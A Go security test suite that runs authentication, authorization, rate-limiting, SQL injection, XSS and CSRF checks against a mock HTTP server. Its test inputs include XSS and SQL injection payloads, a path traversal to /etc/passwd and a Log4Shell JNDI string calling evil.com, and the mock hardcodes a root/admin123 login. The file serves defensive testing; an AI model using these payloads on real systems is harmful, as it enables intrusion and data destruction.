package security

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// SecurityTestSuite contains comprehensive security tests
type SecurityTestSuite struct {
	server *httptest.Server
	client *http.Client
}

func TestSecurityIntegration(t *testing.T) {
	suite := &SecurityTestSuite{
		client: &http.Client{Timeout: 10 * time.Second},
	}
	
	// Setup test server
	suite.setupTestServer()
	defer suite.server.Close()

	t.Run("Authentication Security", suite.testAuthenticationSecurity)
	t.Run("Authorization Security", suite.testAuthorizationSecurity)
	t.Run("Input Validation Security", suite.testInputValidationSecurity)
	t.Run("Session Security", suite.testSessionSecurity)
	t.Run("Rate Limiting", suite.testRateLimiting)
	t.Run("SQL Injection Protection", suite.testSQLInjectionProtection)
	t.Run("XSS Protection", suite.testXSSProtection)
	t.Run("CSRF Protection", suite.testCSRFProtection)
}

func (s *SecurityTestSuite) setupTestServer() {
	// This would setup your actual server for testing
	// For now, using a mock server
	s.server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		// Mock responses based on request path
		switch r.URL.Path {
		case "/api/auth/login":
			s.handleMockLogin(w, r)
		case "/api/admin/users":
			s.handleMockAdminUsers(w, r)
		default:
			http.NotFound(w, r)
		}
	}))
}

func (s *SecurityTestSuite) handleMockLogin(w http.ResponseWriter, r *http.Request) {
	var loginReq struct {
		Username string `json:"username"`
		Password string `json:"password"`
	}
	
	json.NewDecoder(r.Body).Decode(&loginReq)
	
	// Simulate authentication
	if loginReq.Username == "root" && loginReq.Password == "admin123" {
		response := map[string]interface{}{
			"token": "mock-jwt-token",
			"user": map[string]interface{}{
				"id":   1,
				"username": "root",
				"role": "root",
			},
		}
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(response)
	} else {
		w.WriteHeader(http.StatusUnauthorized)
		json.NewEncoder(w).Encode(map[string]string{"error": "Invalid credentials"})
	}
}

func (s *SecurityTestSuite) handleMockAdminUsers(w http.ResponseWriter, r *http.Request) {
	auth := r.Header.Get("Authorization")
	if auth != "Bearer mock-jwt-token" {
		w.WriteHeader(http.StatusUnauthorized)
		return
	}
	
	users := []map[string]interface{}{
		{"id": 1, "username": "root", "role": "root"},
	}
	
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{"users": users})
}

func (s *SecurityTestSuite) testAuthenticationSecurity(t *testing.T) {
	t.Run("should reject invalid credentials", func(t *testing.T) {
		loginData := map[string]string{
			"username": "invalid",
			"password": "invalid",
		}
		
		body, _ := json.Marshal(loginData)
		resp, err := s.client.Post(s.server.URL+"/api/auth/login", "application/json", bytes.NewBuffer(body))
		require.NoError(t, err)
		defer resp.Body.Close()
		
		assert.Equal(t, http.StatusUnauthorized, resp.StatusCode)
	})

	t.Run("should accept valid credentials", func(t *testing.T) {
		loginData := map[string]string{
			"username": "root",
			"password": "admin123",
		}
		
		body, _ := json.Marshal(loginData)
		resp, err := s.client.Post(s.server.URL+"/api/auth/login", "application/json", bytes.NewBuffer(body))
		require.NoError(t, err)
		defer resp.Body.Close()
		
		assert.Equal(t, http.StatusOK, resp.StatusCode)
		
		var response map[string]interface{}
		json.NewDecoder(resp.Body).Decode(&response)
		assert.Contains(t, response, "token")
		assert.Contains(t, response, "user")
	})

	t.Run("should reject weak passwords", func(t *testing.T) {
		// Test password strength requirements
		weakPasswords := []string{"123", "password", "abc", ""}
		
		for _, password := range weakPasswords {
			loginData := map[string]string{
				"username": "testuser",
				"password": password,
			}
			
			body, _ := json.Marshal(loginData)
			resp, err := s.client.Post(s.server.URL+"/api/auth/register", "application/json", bytes.NewBuffer(body))
			require.NoError(t, err)
			resp.Body.Close()
			
			// Should reject weak passwords (assuming registration endpoint exists)
			assert.NotEqual(t, http.StatusOK, resp.StatusCode)
		}
	})
}

func (s *SecurityTestSuite) testAuthorizationSecurity(t *testing.T) {
	t.Run("should deny access without token", func(t *testing.T) {
		resp, err := s.client.Get(s.server.URL + "/api/admin/users")
		require.NoError(t, err)
		defer resp.Body.Close()
		
		assert.Equal(t, http.StatusUnauthorized, resp.StatusCode)
	})

	t.Run("should deny access with invalid token", func(t *testing.T) {
		req, _ := http.NewRequest("GET", s.server.URL+"/api/admin/users", nil)
		req.Header.Set("Authorization", "Bearer invalid-token")
		
		resp, err := s.client.Do(req)
		require.NoError(t, err)
		defer resp.Body.Close()
		
		assert.Equal(t, http.StatusUnauthorized, resp.StatusCode)
	})

	t.Run("should allow access with valid token", func(t *testing.T) {
		req, _ := http.NewRequest("GET", s.server.URL+"/api/admin/users", nil)
		req.Header.Set("Authorization", "Bearer mock-jwt-token")
		
		resp, err := s.client.Do(req)
		require.NoError(t, err)
		defer resp.Body.Close()
		
		assert.Equal(t, http.StatusOK, resp.StatusCode)
	})
}

func (s *SecurityTestSuite) testInputValidationSecurity(t *testing.T) {
	t.Run("should validate email format", func(t *testing.T) {
		invalidEmails := []string{
			"invalid-email",
			"@domain.com",
			"user@",
			"user..name@domain.com",
		}
		
		for _, email := range invalidEmails {
			userData := map[string]string{
				"username": "testuser",
				"email":    email,
				"password": "validpassword123",
			}
			
			body, _ := json.Marshal(userData)
			resp, err := s.client.Post(s.server.URL+"/api/users", "application/json", bytes.NewBuffer(body))
			require.NoError(t, err)
			resp.Body.Close()
			
			// Should reject invalid email formats
			assert.NotEqual(t, http.StatusOK, resp.StatusCode)
		}
	})

	t.Run("should sanitize input data", func(t *testing.T) {
		maliciousInputs := []string{
			"<script>alert('xss')</script>",
			"'; DROP TABLE users; --",
			"../../../etc/passwd",
			"${jndi:ldap://evil.com/a}",
		}
		
		for _, input := range maliciousInputs {
			userData := map[string]string{
				"username": input,
				"email":    "test@example.com",
				"password": "validpassword123",
			}
			
			body, _ := json.Marshal(userData)
			resp, err := s.client.Post(s.server.URL+"/api/users", "application/json", bytes.NewBuffer(body))
			require.NoError(t, err)
			resp.Body.Close()
			
			// Should reject or sanitize malicious input
			assert.NotEqual(t, http.StatusOK, resp.StatusCode)
		}
	})
}

func (s *SecurityTestSuite) testSessionSecurity(t *testing.T) {
	t.Run("should expire sessions", func(t *testing.T) {
		// This would test session expiration logic
		// For now, just verify that sessions have expiration
		loginData := map[string]string{
			"username": "root",
			"password": "admin123",
		}
		
		body, _ := json.Marshal(loginData)
		resp, err := s.client.Post(s.server.URL+"/api/auth/login", "application/json", bytes.NewBuffer(body))
		require.NoError(t, err)
		defer resp.Body.Close()
		
		// Check for secure session cookies
		cookies := resp.Cookies()
		for _, cookie := range cookies {
			if cookie.Name == "session" {
				assert.True(t, cookie.HttpOnly, "Session cookie should be HttpOnly")
				assert.True(t, cookie.Secure, "Session cookie should be Secure")
				assert.NotZero(t, cookie.MaxAge, "Session cookie should have expiration")
			}
		}
	})
}

func (s *SecurityTestSuite) testRateLimiting(t *testing.T) {
	t.Run("should rate limit login attempts", func(t *testing.T) {
		loginData := map[string]string{
			"username": "invalid",
			"password": "invalid",
		}
		
		body, _ := json.Marshal(loginData)
		
		// Make multiple rapid requests
		for i := 0; i < 10; i++ {
			resp, err := s.client.Post(s.server.URL+"/api/auth/login", "application/json", bytes.NewBuffer(body))
			require.NoError(t, err)
			resp.Body.Close()
			
			// After several attempts, should get rate limited
			if i > 5 {
				assert.Equal(t, http.StatusTooManyRequests, resp.StatusCode)
			}
		}
	})
}

func (s *SecurityTestSuite) testSQLInjectionProtection(t *testing.T) {
	t.Run("should prevent SQL injection in search", func(t *testing.T) {
		sqlInjectionPayloads := []string{
			"'; DROP TABLE users; --",
			"' OR '1'='1",
			"' UNION SELECT * FROM users --",
			"'; INSERT INTO users VALUES ('hacker', 'password'); --",
		}
		
		for _, payload := range sqlInjectionPayloads {
			req, _ := http.NewRequest("GET", s.server.URL+"/api/users/search?q="+payload, nil)
			req.Header.Set("Authorization", "Bearer mock-jwt-token")
			
			resp, err := s.client.Do(req)
			require.NoError(t, err)
			resp.Body.Close()
			
			// Should not return successful response for SQL injection
			assert.NotEqual(t, http.StatusOK, resp.StatusCode)
		}
	})
}

func (s *SecurityTestSuite) testXSSProtection(t *testing.T) {
	t.Run("should prevent XSS in user input", func(t *testing.T) {
		xssPayloads := []string{
			"<script>alert('xss')</script>",
			"javascript:alert('xss')",
			"<img src=x onerror=alert('xss')>",
			"<svg onload=alert('xss')>",
		}
		
		for _, payload := range xssPayloads {
			userData := map[string]string{
				"username": "testuser",
				"bio":      payload,
				"email":    "test@example.com",
			}
			
			body, _ := json.Marshal(userData)
			req, _ := http.NewRequest("PUT", s.server.URL+"/api/users/1", bytes.NewBuffer(body))
			req.Header.Set("Authorization", "Bearer mock-jwt-token")
			req.Header.Set("Content-Type", "application/json")
			
			resp, err := s.client.Do(req)
			require.NoError(t, err)
			resp.Body.Close()
			
			// Should sanitize or reject XSS payloads
			if resp.StatusCode == http.StatusOK {
				// If accepted, verify the response doesn't contain raw script tags
				var response map[string]interface{}
				json.NewDecoder(resp.Body).Decode(&response)
				if bio, ok := response["bio"].(string); ok {
					assert.NotContains(t, bio, "<script>")
					assert.NotContains(t, bio, "javascript:")
				}
			}
		}
	})
}

func (s *SecurityTestSuite) testCSRFProtection(t *testing.T) {
	t.Run("should require CSRF token for state-changing operations", func(t *testing.T) {
		userData := map[string]string{
			"username": "testuser",
			"email":    "test@example.com",
			"password": "password123",
		}
		
		body, _ := json.Marshal(userData)
		req, _ := http.NewRequest("POST", s.server.URL+"/api/users", bytes.NewBuffer(body))
		req.Header.Set("Authorization", "Bearer mock-jwt-token")
		req.Header.Set("Content-Type", "application/json")
		// Intentionally not setting CSRF token
		
		resp, err := s.client.Do(req)
		require.NoError(t, err)
		resp.Body.Close()
		
		// Should reject requests without CSRF token
		assert.Equal(t, http.StatusForbidden, resp.StatusCode)
	})
}

// Benchmark tests for performance under load
func BenchmarkAuthenticationLoad(b *testing.B) {
	suite := &SecurityTestSuite{
		client: &http.Client{Timeout: 10 * time.Second},
	}
	suite.setupTestServer()
	defer suite.server.Close()

	loginData := map[string]string{
		"username": "root",
		"password": "admin123",
	}
	body, _ := json.Marshal(loginData)

	b.ResetTimer()
	b.RunParallel(func(pb *testing.PB) {
		for pb.Next() {
			resp, err := suite.client.Post(suite.server.URL+"/api/auth/login", "application/json", bytes.NewBuffer(body))
			if err != nil {
				b.Fatal(err)
			}
			resp.Body.Close()
		}
	})
}

func BenchmarkAuthorizationLoad(b *testing.B) {
	suite := &SecurityTestSuite{
		client: &http.Client{Timeout: 10 * time.Second},
	}
	suite.setupTestServer()
	defer suite.server.Close()

	b.ResetTimer()
	b.RunParallel(func(pb *testing.PB) {
		for pb.Next() {
			req, _ := http.NewRequest("GET", suite.server.URL+"/api/admin/users", nil)
			req.Header.Set("Authorization", "Bearer mock-jwt-token")
			
			resp, err := suite.client.Do(req)
			if err != nil {
				b.Fatal(err)
			}
			resp.Body.Close()
		}
	})
}